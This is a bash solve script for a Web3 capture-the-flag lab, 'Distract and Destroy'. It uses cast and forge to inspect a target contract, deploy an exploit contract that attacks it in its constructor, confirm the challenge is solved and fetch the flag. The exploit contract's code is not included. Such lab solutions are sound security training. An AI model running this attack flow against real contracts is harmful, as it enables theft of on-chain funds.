#!/usr/bin/env bash
# Solve the "Distract and Destroy" Web3 lab.
#
# Required:
#   PRIVATE_KEY  player wallet private key
# Optional (defaults match the lab instance used for this writeup):
#   RPC          challenge RPC URL        (default: <challenge-rpc-url>)
#   SETUP        Setup contract address   (default: <setup-address>)
#   TARGET       target address; if unset it is read from Setup.TARGET()
#   FLAG_URL     flag endpoint            (default: <scheme://host:port>/flag)
#
# Usage:
#   PRIVATE_KEY=0x... ./solve.sh
set -euo pipefail
cd "$(dirname "$0")"

: "${RPC:?Set RPC to the challenge RPC URL}"
: "${SETUP:?Set SETUP to the Setup contract address}"
FLAG_URL="${FLAG_URL:-${RPC%/rpc}/flag}"
: "${PRIVATE_KEY:?Set PRIVATE_KEY to the player wallet private key}"

PLAYER="$(cast wallet address --private-key "$PRIVATE_KEY")"
TARGET="${TARGET:-$(cast call "$SETUP" "TARGET()(address)" --rpc-url "$RPC")}"

echo "[*] RPC        : $RPC"
echo "[*] Setup      : $SETUP"
echo "[*] Target     : $TARGET"
echo "[*] Player     : $PLAYER"
echo "[*] Before     : ${TARGET} balance = $(cast balance "$TARGET" --rpc-url "$RPC") wei"
echo "[*] lifePoints : $(cast call "$TARGET" 'lifePoints()(uint256)' --rpc-url "$RPC")"
echo "[*] aggro      : $(cast call "$TARGET" 'aggro()(address)' --rpc-url "$RPC")"

echo "[*] Building exploit..."
forge build --silent

echo "[*] Deploying exploit (constructor performs the whole attack)..."
forge create Exploit.sol:Exploit \
  --rpc-url "$RPC" \
  --private-key "$PRIVATE_KEY" \
  --broadcast \
  --constructor-args "$TARGET"

SOLVED="$(cast call "$SETUP" 'isSolved()(bool)' --rpc-url "$RPC")"
echo "[*] After      : ${TARGET} balance = $(cast balance "$TARGET" --rpc-url "$RPC") wei"
echo "[*] lifePoints : $(cast call "$TARGET" 'lifePoints()(uint256)' --rpc-url "$RPC")"
echo "[*] isSolved() : $SOLVED"

if [ "$SOLVED" != "true" ]; then
  echo "[!] Challenge is not solved" >&2
  exit 1
fi

echo "[*] Fetching flag..."
curl -s -f "$FLAG_URL"
echo
